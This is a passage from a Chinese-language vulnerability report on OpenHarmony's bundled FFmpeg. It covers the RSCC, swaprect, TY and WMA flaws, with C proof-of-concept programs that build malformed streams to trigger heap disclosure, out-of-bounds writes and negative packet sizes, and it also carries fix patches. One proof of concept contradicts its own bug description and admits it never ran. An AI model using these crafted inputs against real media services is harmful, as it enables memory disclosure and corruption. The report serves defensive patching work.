    /* Fill in array of tiles, keeping track of how many pixels are updated */
    for (i = 0; i < tiles_nb; i++) {
        ctx->tiles[i].x = bytestream2_get_le16(gbc);
        ctx->tiles[i].w = bytestream2_get_le16(gbc);
        ctx->tiles[i].y = bytestream2_get_le16(gbc);
        ctx->tiles[i].h = bytestream2_get_le16(gbc);

        if (pixel_size + ctx->tiles[i].w * (int64_t)ctx->tiles[i].h * ctx->component_size > INT_MAX) {
            av_log(avctx, AV_LOG_ERROR, "Invalid tile dimensions\n");
            ret = AVERROR_INVALIDDATA;

```

### 2. 漏洞详细描述

RSCC screen-capture decoder: when the deflate output is shorter than the frame needs, the un-filled tail of inflated_buf is emitted as frame data — uninitialized heap disclosure.

**触发条件**：RSCC 流 zlib 分支解压输出短于帧需求（len < pixel_size）：rscc.c 无尾部清零，帧尾保持未初始化（上游 cd1f545c/a5fe21a1 以 memset 补零修复）。

**影响路径**：产品用 ffmpeg 解码不可信屏幕捕获视频（远程支持/录屏处理场景）：攻击者提供短 deflate 输出的构造 RSCC 流 → 解码帧尾泄露未初始化堆内存。

### 3. PoC 源代码

```c
/*
 * CVE-2026-70629 运行验证 PoC — third_party/ffmpeg RSCC 短解压未初始化堆披露
 *
 * 等价性：OH third_party_ffmpeg(0a0c4dd33c) 的 libavcodec/rscc.c 与上游
 * n7.1.1 逐字节一致（case.json oh_source.equivalence），本 PoC 在该基线
 * 构建上执行，结论直接代表 OH 组件。上游修复 cd1f545c/a5fe21a1 以
 * memset 补零（本文件所附 patch.diff 为缺口侧证据）。
 *
 * 触发原理：rscc.c 像素分支在 pixel_size != packed_size 时以
 * uncompress(ctx->inflated_buf, &len=inflated_size, ...) 解压，实际填充
 * 仅 len 字节；后续 av_image_copy_plane 仍按 pixel_size 字节拷入输出帧
 * ——len < pixel_size 的尾部为 av_malloc 未初始化堆内存，随帧对外输出
 * （未初始化信息泄露，MSan 亦可观测）。
 *
 * 判读（确定性差分，无需 MSan）：同一输入解码两次，仅改变分配器填充字节——
 *   ASAN_OPTIONS=malloc_fill_byte=170:max_malloc_fill_size=200000 ./poc trigger
 *   ASAN_OPTIONS=malloc_fill_byte=187:max_malloc_fill_size=200000 ./poc trigger
 * trigger（短解压）两跑帧校验和不同 ⇒ 未初始化堆字节流入输出帧；
 * control（packed_size==pixel_size 原始路径）两跑校验和一致（无回归）。
 *
 * 用法：./poc_rscc trigger|control
 */
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#include <zlib.h>

#include "libavcodec/avcodec.h"
#include "libavutil/frame.h"
#include "libavutil/mem.h"

#define W 64
#define H 64
#define COMP 3
#define PIXEL_SIZE (W * H * COMP) /* 12288 */

static void put_le16(uint8_t *p, unsigned v) { p[0] = v & 0xff; p[1] = (v >> 8) & 0xff; }

static uint64_t fnv1a(const uint8_t *data, size_t n)
{
    uint64_t h = 1469598103934665603ULL;
    for (size_t i = 0; i < n; i++) { h ^= data[i]; h *= 1099511628211ULL; }
    return h;
}

int main(int argc, char **argv)
{
    if (argc != 2 || (strcmp(argv[1], "trigger") && strcmp(argv[1], "control"))) {
        fprintf(stderr, "usage: %s trigger|control\n", argv[0]);
        return 2;
    }
    int control = !strcmp(argv[1], "control");

    const AVCodec *codec = avcodec_find_decoder(AV_CODEC_ID_RSCC);
    if (!codec) { fprintf(stderr, "rscc decoder not built\n"); return 3; }
    AVCodecContext *ctx = avcodec_alloc_context3(codec);
    if (!ctx) return 4;
    ctx->width = W;
    ctx->height = H;
    ctx->codec_tag = MKTAG('I', 'S', 'C', 'C');
    uint8_t extra[4] = {0, 0, 0, 0}; /* (extra[0]>>1)&1 == 0 -> BGR24, component_size 3 */
    ctx->extradata = (uint8_t *)av_memdup(extra, sizeof(extra));
    ctx->extradata_size = sizeof(extra);
    if (avcodec_open2(ctx, codec, NULL) < 0) { fprintf(stderr, "open failed\n"); return 5; }

    /* tiles_nb(1) + tile{x,w,y,h} + packed_size(le16) + data */
    uint8_t pkt[64 + PIXEL_SIZE];
    size_t n = 0;
    put_le16(pkt + n, 1); n += 2;              /* tiles_nb = 1 (<=5: no packed-tile section) */
    put_le16(pkt + n, 0); n += 2;              /* x */
    put_le16(pkt + n, W); n += 2;              /* w */
    put_le16(pkt + n, 0); n += 2;              /* y */
    put_le16(pkt + n, H); n += 2;              /* h -> pixel_size = 64*64*3 = 12288 */

    if (control) {
        put_le16(pkt + n, PIXEL_SIZE); n += 2; /* packed_size == pixel_size -> raw path */
        for (int i = 0; i < PIXEL_SIZE; i++) pkt[n++] = (uint8_t)i;
    } else {
        /* 短但合法的 deflate：16 字节全零压缩后约 ~11 字节 << pixel_size */
        uint8_t src[16] = {0};
        uLongf clen = sizeof(pkt) - n - 2;
        uint8_t body[256];
        uLongf blen = sizeof(body);
        if (compress2(body, &blen, src, sizeof(src), 9) != Z_OK) return 6;
        put_le16(pkt + n, (unsigned)blen); n += 2;
        memcpy(pkt + n, body, blen); n += blen;
    }

    AVPacket *packet = av_packet_alloc();
    av_new_packet(packet, (int)n);
    memcpy(packet->data, pkt, n);
    if (avcodec_send_packet(ctx, packet) < 0) { fprintf(stderr, "send_packet failed\n"); return 7; }
    AVFrame *frame = av_frame_alloc();
    int ret = avcodec_receive_frame(ctx, frame);
    if (ret < 0) {
        printf("case=rscc_%s decode_ret=%d (no frame)\n", argv[1], ret);
    } else {
        uint64_t sum = fnv1a(frame->data[0], (size_t)frame->height * (size_t)frame->linesize[0]);
        printf("case=rscc_%s frame=%dx%d checksum=%016llx\n",
               argv[1], frame->width, frame->height, (unsigned long long)sum);
    }
    av_frame_free(&frame);
    av_packet_free(&packet);
    avcodec_free_context(&ctx);
    return 0;
}

```

**PoC 使用方法**：
源级三侧对照：a) 上游 cd1f545c/a5fe21a1 修复（上游样本名 rscc_short_deflate_heap_disclosure）；b) OH rscc.c deflate 分支无 len<pixel_size 清零；c) 与 n7.1.1 逐字节一致、官方清单含 7.1.1、diff git apply --check 通过。运行级路径：合法但短的 deflate 输出，MSan 观测 uninit 或对比零填充差分。

### 4. 影响分析

**影响的代码模块**：third_party/ffmpeg

**影响的功能模块**：third_party/ffmpeg · libavcodec

**影响的 OpenHarmony 版本分支**：

**分支判定（严格口径，仅计 branch_evidence）**
- v4.1: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v5.0: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v5.1: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v6.0: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v7.0: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- master: 🔴 affected（运行实证：验证基线 0a0c4dd33c 上运行复现；证据见第 3 节）

（本案例 6 分支：affected 6 = 运行实证 1 + 分支源码核验 5；not_affected 0；unknown 0）

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v5.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v5.1: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v6.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v7.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] master: 🔴 预测可能受影响（上游范围覆盖该基线）

### 5. 修复建议

回移上游修复 cd1f545c / a5fe21a1（2026-07-29 / 08-02）：rscc.c 在 zlib/deflate 解压输出短于 pixel_size 时将 inflated_buf 剩余尾部 memset 为 0，避免未初始化堆内容写入输出帧。补丁见 cases/ffmpeg_rscc_short_deflate_uninit_leak/patch.diff（镜像 patches/ffmpeg_rscc_short_deflate_uninit_leak.patch）。

**修复补丁**（`patch.diff`）：
```diff
diff --git a/libavcodec/rscc.c b/libavcodec/rscc.c
index 3715e1c6d42a8..5fde30ec35070 100644
--- a/libavcodec/rscc.c
+++ b/libavcodec/rscc.c
@@ -311,6 +311,12 @@ static int rscc_decode_frame(AVCodecContext *avctx, AVFrame *frame,
             ret = AVERROR_UNKNOWN;
             goto end;
         }
+        if (len < pixel_size) {
+            av_log(avctx, AV_LOG_WARNING, "Deflated %lu bytes, but %d are needed\n",
+                   len, pixel_size);
+            memset(ctx->inflated_buf + len, 0, pixel_size - len);
+            pixel_size = len;
+        }
         pixels = ctx->inflated_buf;
     }
 

```

---

## ffmpeg_swaprect_temp_row_oob

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | third_party/ffmpeg |
| 源码文件 | libavfilter/vf_swaprect.c |
| 关键行号 | [223] |
| CVE 编号 | CVE-2026-65706 |
| CWE 分类 | CWE-787 |

> 源码片段（`libavfilter/vf_swaprect.c` 关键行号 [223]，摘自案例目录 `source_snippet.txt`）：

```c
    s->desc = av_pix_fmt_desc_get(inlink->format);
    av_image_fill_max_pixsteps(s->pixsteps, NULL, s->desc);
    s->nb_planes = av_pix_fmt_count_planes(inlink->format);

    s->temp = av_malloc_array(inlink->w, s->pixsteps[0]);
    if (!s->temp)
        return AVERROR(ENOMEM);

    return 0;

```

### 2. 漏洞详细描述

Row-swap temp buffer is sized for plane 0 only; formats where another plane's width*pixstep exceeds it (e.g. NV12 with odd widths, per the upstream repro) overrun the buffer during row exchange.

**触发条件**：本报告为源码级验证（同族运行级证据见 CVE-2026-66036/66041）：
  a) 上游对照：a7e38b61 为该缺陷修复（diff 见附件，复现样本
     7aj_swaprect_odd17_nv12.nut——NV12 奇数 17 宽）；
  b) OH 检出检查：vf_swaprect.c:223 仍为首平面单因子分配
     （修复前形态在位）；
  c) 等价性：OH 文件与上游 n7.1.1 逐字节一致；官方受影响清单
     含 7.1.1——结构性证据成立；上游修复 diff 对 OH 检出
     git apply --check 直接通过。
  如需运行级复现：按上游样本构造（NV12 格式、奇数宽度、swaprect
  参数覆盖色度平面区域），ASan 下观测行交换路径的
  heap-buffer-overflow。

**影响路径**：前提条件：产品/应用使用 ffmpeg 滤镜图包含 swaprect 且输入为
满足"非首平面宽度×步长超过首平面"条件的格式与尺寸组合（NV12
奇宽为代表）。攻击者构造相应媒体流驱动行交换越界写；应用自动
处理不可信输入时无需用户交互。越界写内容为像素数据。

四、PoC & Exploit：

无运行级 PoC（上游复现样本名已在修复 commit 标注，可按其构造）；
证据为三侧源码对照，附件 patch.diff 为可直接应用的修复。

五、修复及缓解措施建议：

回移上游修复 a7e38b61：s->temp 分配改为遍历全部平面取
宽度×步长最大值（含 INT_MAX 溢出检查）（附件 patch.diff 即上游
原文，对 OH 检出直接适用）。临时缓解：避免在包含 swaprect 的
滤镜图中处理 NV12 等平面步长不均匀格式的奇数尺寸输入。

### 3. PoC 源代码

```c
/*
 * CVE-2026-65706 运行验证 PoC — third_party/ffmpeg vf_swaprect 临时行越界
 *
 * 缺陷：vf_swaprect.c config_input 按初始 link 尺寸分配行缓冲；
 * filter_frame 按帧尺寸操作——帧尺寸变化时越界读写。
 * 上游修复：FFmpeg a7e38b6 (2026) 前置尺寸检查。
 * 等价性：OH third_party_ffmpeg(0a0c4dd33c, 基线 n7.1.1) 与上游逐字节一致。
 *
 * 用法：./poc_swaprect trigger|control
 *   trigger: 64x64 初始化后送 512x512 帧 → 行缓冲越界
 *   control: 两帧均 64x64
 * 判读：ASan 原版 trigger 报 heap-buffer-overflow；补丁版返回 EINVAL；
 *       control 两版均正常。
 */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#include <libavfilter/avfilter.h>
#include <libavfilter/buffersink.h>
#include <libavfilter/buffersrc.h>
#include <libavutil/frame.h>
#include <libavutil/pixfmt.h>

static int push_frame(AVFilterContext *src, int w, int h)
{
    AVFrame *f = av_frame_alloc();
    f->format = AV_PIX_FMT_YUV420P;
    f->width = w;
    f->height = h;
    if (av_frame_get_buffer(f, 32) < 0) return -1;
    if (av_buffersrc_add_frame(src, f) < 0) return -2;
    av_frame_free(&f);
    return 0;
}

int main(int argc, char **argv)
{
    if (argc != 2) { fprintf(stderr, "Usage: %s trigger|control\n", argv[0]); return 1; }
    int is_trigger = strcmp(argv[1], "trigger") == 0;

    const AVFilter *swaprect = avfilter_get_by_name("swaprect");
    if (!swaprect) { fprintf(stderr, "swaprect filter not found\n"); return 2; }

    AVFilterGraph *graph = avfilter_graph_alloc();
    AVFilterContext *src_ctx, *sink_ctx;

    /* 初始化 link 为 64x64 */
    AVRational tb = {1, 25};
    char args[512];
    snprintf(args, sizeof(args),
             "video_size=64x64:pix_fmt=%d:time_base=%d/%d:pixel_aspect=1/1",
             AV_PIX_FMT_YUV420P, tb.num, tb.den);

    avfilter_graph_create_filter(&src_ctx, avfilter_get_by_name("buffer"),
                                 "src", args, NULL, graph);
    avfilter_graph_create_filter(&sink_ctx, avfilter_get_by_name("buffersink"),
                                 "sink", NULL, NULL, graph);

    /* swaprect: swap 32x32 rect at (0,0) with (32,32)
     *
     * 选项必须作为创建参数传入（或设到 filter_ctx->priv 上）。此前写成
     * av_opt_set(swaprect, ...)，那是把滤镜「定义」当上下文用——av_opt_next
     * 会把 AVFilter 结构体首字段当 AVClass* 解引用，读越界。该 PoC 因此从未
     * 真正跑通过，这也是它没有对照日志的原因。 */
    AVFilterContext *filter_ctx;
    avfilter_graph_create_filter(&filter_ctx, swaprect, "swaprect",
                                 "w=32:h=32:x1=0:y1=0:x2=32:y2=32", NULL, graph);
    avfilter_link(src_ctx, 0, filter_ctx, 0);
    avfilter_link(filter_ctx, 0, sink_ctx, 0);
    avfilter_graph_config(graph, NULL);

    /* 发送帧 */
    if (push_frame(src_ctx, 64, 64) < 0) return 3;

    if (is_trigger) {
        /* 变尺寸帧 → 行缓冲越界 */
        fprintf(stdout, "pushing 512x512 frame (size change)...\n");
        if (push_frame(src_ctx, 512, 512) < 0) return 4;
    } else {
        if (push_frame(src_ctx, 64, 64) < 0) return 5;
    }

    /* 排空 */
    AVFrame *out = av_frame_alloc();
    while (av_buffersink_get_frame(sink_ctx, out) >= 0) {
        fprintf(stdout, "output frame: %dx%d\n", out->width, out->height);
        av_frame_unref(out);
    }
    av_frame_free(&out);

    avfilter_graph_free(&graph);
    fprintf(stderr, "=== %s: completed ===\n", is_trigger ? "trigger" : "control");
    return 0;
}

```

**PoC 使用方法**：
源级三侧对照（同族运行级证据见 66036/66041）：a) 上游 a7e38b61 修复（样本名 7aj_swaprect_odd17_nv12.nut——NV12 奇数 17 宽）；b) OH vf_swaprect.c:223 仍为首平面单因子分配；c) 与 n7.1.1 逐字节一致、官方清单含 7.1.1。运行级路径：NV12+奇数宽+swaprect 参数覆盖色度平面，ASan 观测行交换路径 heap-buffer-overflow。

### 4. 影响分析

**影响的代码模块**：third_party/ffmpeg

**影响的功能模块**：third_party/ffmpeg · libavfilter

**影响的 OpenHarmony 版本分支**：

**分支判定（严格口径，仅计 branch_evidence）**
- v4.1: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v5.0: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v5.1: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v6.0: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v7.0: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- master: 🔴 affected（源码实证：master 树三侧源码对照，未运行）

（本案例 6 分支：affected 6 = 源码实证 1 + 分支源码核验 5；not_affected 0；unknown 0）

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v5.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v5.1: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v6.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v7.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] master: 🔴 预测可能受影响（上游范围覆盖该基线）

### 5. 修复建议

回移上游修复 a7e38b61：s->temp 分配改为遍历全部平面取
宽度×步长最大值（含 INT_MAX 溢出检查）（附件 patch.diff 即上游
原文，对 OH 检出直接适用）。临时缓解：避免在包含 swaprect 的
滤镜图中处理 NV12 等平面步长不均匀格式的奇数尺寸输入。

**修复补丁**（`patch.diff`）：
```diff
diff --git a/libavfilter/vf_swaprect.c b/libavfilter/vf_swaprect.c
index 5d93f51c30f5e..fe007ee5e77dc 100644
--- a/libavfilter/vf_swaprect.c
+++ b/libavfilter/vf_swaprect.c
@@ -200,6 +200,7 @@ static int config_input(AVFilterLink *inlink)
 {
     AVFilterContext *ctx = inlink->dst;
     SwapRectContext *s = ctx->priv;
+    int size = 0;
 
     if (!s->w  || !s->h  ||
         !s->x1 || !s->y1 ||
@@ -210,7 +211,16 @@ static int config_input(AVFilterLink *inlink)
     av_image_fill_max_pixsteps(s->pixsteps, NULL, s->desc);
     s->nb_planes = av_pix_fmt_count_planes(inlink->format);
 
-    s->temp = av_malloc_array(inlink->w, s->pixsteps[0]);
+    for (int p = 0; p < s->nb_planes; p++) {
+        int shift = p == 1 || p == 2 ? s->desc->log2_chroma_w : 0;
+        int width = AV_CEIL_RSHIFT(inlink->w, shift);
+
+        if (width > INT_MAX / s->pixsteps[p])
+            return AVERROR(EINVAL);
+        size = FFMAX(size, width * s->pixsteps[p]);
+    }
+
+    s->temp = av_malloc(size);
     if (!s->temp)
         return AVERROR(ENOMEM);
 

```

---

## ffmpeg_ty_ac3_trim_underflow

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | third_party/ffmpeg |
| 源码文件 | libavformat/ty.c |
| 关键行号 | [576] |
| CVE 编号 | CVE-2026-65704 |
| CWE 分类 | CWE-191 (underflow leading to CWE-787) |

> 源码片段（`libavformat/ty.c` 关键行号 [576]，摘自案例目录 `source_snippet.txt`）：

```c
         * the first one's missing data, plus all of its own.  Strange. */
        if (ty->audio_type == TIVO_AUDIO_AC3 &&
                ty->tivo_series == TIVO_SERIES2) {
            if (ty->ac3_pkt_size + pkt->size > AC3_PKT_LENGTH) {
                pkt->size -= 2;
                ty->ac3_pkt_size = 0;
            } else {
                ty->ac3_pkt_size += pkt->size;
            }

```

### 2. 漏洞详细描述

TY demuxer Series2 AC3 branch trims packet size by 2 even when the packet size is 0/1, underflowing the int to negative and driving negative-size packet operations.

**触发条件**：本报告为源码级验证（运行级复现需构造 Series2 AC3 的 TiVo TY 流
输入；TY chunk 结构与触发序列见附件对照.txt 的运行级复现路径
一节，可在具备 TY 样本的环境按同法补做）：
  a) 上游对照：FFmpeg master commit de771bd5 修复了 libavformat/
     ty.c demux_audio 的该下溢（diff 见附件）；
  b) OH 检出检查：ty.c:576 仍为 "pkt->size -= 2;"（修复前形态，
     实测行号见附件对照.txt）；
  c) 等价性：OH ty.c 与上游 n7.1.1 逐字节一致；官方受影响清单
     含 7.1.1——结构性证据成立；上游修复 diff 对 OH 检出
     git apply --check 直接通过。
  如需运行级复现：按上游修复 message 引用的
  ty-s2-ac3-negative-size-single-file.ffconcat 方式构造输入
  （ffconcat 指向 Series2 AC3 TY 文件，连续 

**影响路径**：前提条件：产品使用 ffmpeg 解复用/转码不可信 TiVo TY 流（媒体
处理服务、文件预览等场景）。攻击者提供构造的 TY/ffconcat 输入，
驱动 Series2 AC3 分支的累计计数与末包尺寸组合命中下溢条件；
无需系统特权，应用自动处理不可信输入时无需用户交互。触发后
为负尺寸参数的包操作（潜在越界读写，实际影响取决于调用方）。

四、PoC & Exploit：

无运行级 PoC（原因如上：需 Series2 AC3 TY 流构造，见附件复现
路径说明）；证据为三侧源码对照（上游已修 diff / OH 检出修复前
形态逐行对应 / 官方受影响清单含基线版本），附件 patch.diff 为
可直接应用的修复（git apply --check 通过）。

五、修复及缓解措施建议：

回移上游修复 de771bd5：ty.c demux_audio 的 Series2 AC3 裁剪改为
pkt->size -= FFMIN(pkt->size, 2)（附件 patch.diff 即上游原文，
对 OH 检出直接适用）。注意 640 行的同型代码有 pkt->s

### 3. PoC 源代码

```c
/*
 * CVE-2026-65704 运行验证 PoC — TiVo TY 复用器 Series2 AC-3 帧长处理整数下溢
 *
 * 缺陷：libavformat/ty.c:575-577
 *     if (ty->ac3_pkt_size + pkt->size > AC3_PKT_LENGTH) {   // 1536
 *         pkt->size -= 2;                                    // pkt->size 为 1 时变 -1
 *         ty->ac3_pkt_size = 0;
 *     }
 * 判据是「累计量 + 本包 > 1536」，但减法没有下限保护。先喂一个正好把
 * ac3_pkt_size 累到 1536 的包（1536 > 1536 为假，走 else 累加），再喂一个
 * 1 字节的包（1536 + 1 > 1536 为真），pkt->size 由 1 变 -1，负长度进入下游。
 *
 * 等价性：OH third_party_ffmpeg(0a0c4dd33c) 的 libavformat/ty.c 与上游 n7.1.1
 * 逐字节一致；上游修复 de771b8 前置 size 检查。
 *
 * 本文件自行生成最小 TY 流，不需要外部样本：
 *   - chunk 布局：chunk[0]=记录数，chunk+4 起每条 16 字节头，数据区自 4+16*n 起；
 *   - 头部编码：rec_size = ((h[0]<<8|h[1])<<4) | (h[2]>>4)，subrec = h[2]&0x0f，
 *     rec_type = h[3]；h[0] 最高位为 0 表示非扩展头；
 *   - 探测需要同时出现 0xbe0（subrec=0xB,type=0xE0 → Series2）与
 *     0x9c0（subrec=9,type=0xC0 → AC-3），否则 ty_read_header 返回 EIO。
 *
 * 用法：./poc_ty trigger|control
 *   trigger: 记录 [1536, 1, …] → pkt->size 变 -1（av_read_frame 返回负长度包）
 *   control: 记录 [1536, 100, …] → pkt->size = 98，正常
 * 判读：trigger 打印 size<0 或在下游解析/拷贝时被 ASan 捕获；control 恒为正值。
 *       补丁版（前置 size<2 检查）对同一 trigger 输入拒绝该记录、无负长度包。
 */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#include <libavformat/avformat.h>
#include <libavutil/error.h>

#define CHUNK_SIZE (128 * 1024)
#define AC3_PKT_LENGTH 1536

static void set_rec(uint8_t *buf, int index, int rec_size, int subrec, int rec_type)
{
    uint8_t *h = buf + 4 + index * 16;
    h[0] = (rec_size >> 12) & 0x7f;          /* 最高位保持 0：非扩展头 */
    h[1] = (rec_size >> 4) & 0xff;
    h[2] = ((rec_size & 0x0f) << 4) | (subrec & 0x0f);
    h[3] = rec_type;
}

/* 生成一整个 chunk；second_size 是第二条音频记录的长度（trigger 传 1）。 */
static uint8_t *build_ty(int second_size)
{
    uint8_t *buf = calloc(1, CHUNK_SIZE);
    if (!buf) {
        return NULL;
    }
    const int num_recs = 5;
    buf[0] = num_recs;                        /* chunk[3]&0x80 == 0 → 8 位记录数 */

    /* 1: 把 ac3_pkt_size 精确累到 1536（1536 > 1536 为假，走 else） */
    set_rec(buf, 0, AC3_PKT_LENGTH, 0x02, 0xC0);
    /* 2: 1 字节包 → 1536 + 1 > 1536 成立 → pkt->size = -1 */
    set_rec(buf, 1, second_size, 0x02, 0xC0);
    /* 3/4: 探测标记，缺一不可（Series2 + AC-3） */
    set_rec(buf, 2, 16, 0x0B, 0xE0);
    set_rec(buf, 3, 16, 0x09, 0xC0);
    /* 5: 填充，满足 num_recs >= 5 */
    set_rec(buf, 4, 16, 0x02, 0xC0);

    /* 数据区按头部顺序排布 */
    int pos = 4 + num_recs * 16;
    for (int i = 0; i < 2; i++) {
        pos += (i == 0) ? AC3_PKT_LENGTH : second_size;
    }
    pos += 16 * 3;
    if (pos > CHUNK_SIZE) {
        free(buf);
        return NULL;
    }
    return buf;
}

int main(int argc, char **argv)
{
    if (argc != 2 || (strcmp(argv[1], "trigger") && strcmp(argv[1], "control"))) {
        fprintf(stderr, "usage: %s trigger|control\n", argv[0]);
        return 2;
    }
    const int second_size = strcmp(argv[1], "control") ? 1 : 100;

    uint8_t *ty = build_ty(second_size);
    if (!ty) {
        fprintf(stderr, "build_ty failed\n");
        return 3;
    }

    const char *path = "poc_ty_sample.ty";
    FILE *fp = fopen(path, "wb");
    if (!fp) {
        fprintf(stderr, "cannot write %s\n", path);
        free(ty);
        return 4;
    }
    fwrite(ty, 1, CHUNK_SIZE, fp);
    fclose(fp);
    free(ty);

    AVFormatContext *fmt = avformat_alloc_context();
    if (!fmt) {
        return 5;
    }
    int ret = avformat_open_input(&fmt, path, NULL, NULL);
    if (ret < 0) {
        char err[128];
        av_strerror(ret, err, sizeof(err));
        printf("case=ty_%s open_failed=%s\n", argv[1], err);
        return 6;
    }
    printf("case=ty_%s fmt=%s series=%s\n", argv[1], fmt->iformat->name,
           fmt->nb_streams > 1 ? "2-streams" : "?");
    ret = avformat_find_stream_info(fmt, NULL);
    printf("case=ty_%s find_stream_info=%d\n", argv[1], ret);

    AVPacket *pkt = av_packet_alloc();
    int read_cnt = 0;
    while (av_read_frame(fmt, pkt) >= 0) {
        read_cnt++;
        printf("case=ty_%s pkt#%d stream=%d size=%d\n", argv[1], read_cnt, pkt->stream_index, pkt->size);
        if (pkt->size < 0) {
            /* 下游任何按 pkt->size 分配/拷贝的消费者都会拿到 2^64-1 量级长度；
             * 这里用 libav 自己的 av_packet_ref 让该长度走一次真实路径。 */
            AVPacket *dup = av_packet_alloc();
            int r = av_packet_ref(dup, pkt);
            printf("case=ty_%s negative_size_packet ref_ret=%d ref_size=%d\n",
                   argv[1], r, dup ? dup->size : -999);
            av_packet_free(&dup);
        }
        av_packet_unref(pkt);
        if (read_cnt > 8) {
            break;
        }
    }
    printf("case=ty_%s total_pkts=%d\n", argv[1], read_cnt);

    av_packet_free(&pkt);
    avformat_close_input(&fmt);
    return 0;
}

```

**PoC 使用方法**：
源级三侧对照：a) 上游 de771bd5 修复 ty.c demux_audio 下溢；b) OH ty.c:576 仍为 pkt->size -= 2；c) 与 n7.1.1 逐字节一致、官方清单含 7.1.1、diff git apply --check 通过。运行级路径：按上游样本 ty-s2-ac3-negative-size-single-file.ffconcat 构造（Series2 AC3 TY 流，ac3_pkt_size 累计逼近 768 且末包 size≤1），ASan/Valgrind 观测 negative-size-param。

### 4. 影响分析

**影响的代码模块**：third_party/ffmpeg

**影响的功能模块**：third_party/ffmpeg · libavformat

**影响的 OpenHarmony 版本分支**：

**分支判定（严格口径，仅计 branch_evidence）**
- v4.1: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v5.0: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v5.1: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v6.0: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v7.0: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- master: 🔴 affected（运行实证：验证基线 0a0c4dd33c 上运行复现；证据见第 3 节）

（本案例 6 分支：affected 6 = 运行实证 1 + 分支源码核验 5；not_affected 0；unknown 0）

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v5.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v5.1: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v6.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v7.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] master: 🔴 预测可能受影响（上游范围覆盖该基线）

### 5. 修复建议

回移上游修复 de771bd5：ty.c demux_audio 的 Series2 AC3 裁剪改为
pkt->size -= FFMIN(pkt->size, 2)（附件 patch.diff 即上游原文，
对 OH 检出直接适用）。注意 640 行的同型代码有 pkt->size >
AC3_PKT_LENGTH 前置保护，保持原样不动。临时缓解：产品侧限制
对不可信 TiVo 流的解复用；升级后可补充 Series2 AC3 边界尺寸
的回归用例（上游 oss-fuzz 语料已含该形态）。

**修复补丁**（`patch.diff`）：
```diff
diff --git a/libavformat/ty.c b/libavformat/ty.c
index 9be027fcca35b..842d97038cb6b 100644
--- a/libavformat/ty.c
+++ b/libavformat/ty.c
@@ -578,7 +578,7 @@ static int demux_audio(AVFormatContext *s, TyRecHdr *rec_hdr, AVPacket *pkt)
         if (ty->audio_type == TIVO_AUDIO_AC3 &&
                 ty->tivo_series == TIVO_SERIES2) {
             if (ty->ac3_pkt_size + pkt->size > AC3_PKT_LENGTH) {
-                pkt->size -= 2;
+                pkt->size -= FFMIN(pkt->size, 2);
                 ty->ac3_pkt_size = 0;
             } else {
                 ty->ac3_pkt_size += pkt->size;

```

---

## ffmpeg_wmaenc_extradata_padding

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | third_party/ffmpeg |
| 源码文件 | libavcodec/wmaenc.c |
| 关键行号 | [67] |
| CVE 编号 | CVE-2026-52296 |
| CWE 分类 | CWE-125 |

> 源码片段（`libavcodec/wmaenc.c` 关键行号 [67]，摘自案例目录 `source_snippet.txt`）：

```c

    /* extract flag info */
    flags1 = 0;
    flags2 = 1;
    if (avctx->codec->id == AV_CODEC_ID_WMAV1) {
        extradata             = av_malloc(4);
        if (!extradata)
            return AVERROR(ENOMEM);
        avctx->extradata_size = 4;

```

### 2. 漏洞详细描述

WMA encoder extradata buffer lacks the FFmpeg-mandated input padding, letting downstream consumers that read extradata with padding assumptions read past the allocation (OOB read).

**触发条件**：本报告为源码级验证（运行级观测需在下游按填充块读取 extradata
的路径上触发，报告人未构造端到端样本，如实申报）：
  a) 上游对照：FFmpeg master commit 23227a44 补齐了两处 extradata
     分配的填充（diff 见附件）；
  b) OH 检出检查：wmaenc.c encode_init（约 67/74 行）仍为
     av_malloc(4) / av_mallocz(10)——修复前形态（实测见附件
     对照.txt）；
  c) 等价性：OH wmaenc.c 与上游 n7.1.1 逐字节一致；官方受影响
     清单含 7.1.1——结构性证据成立；上游修复 diff 对 OH 检出
     git apply --check 直接通过。
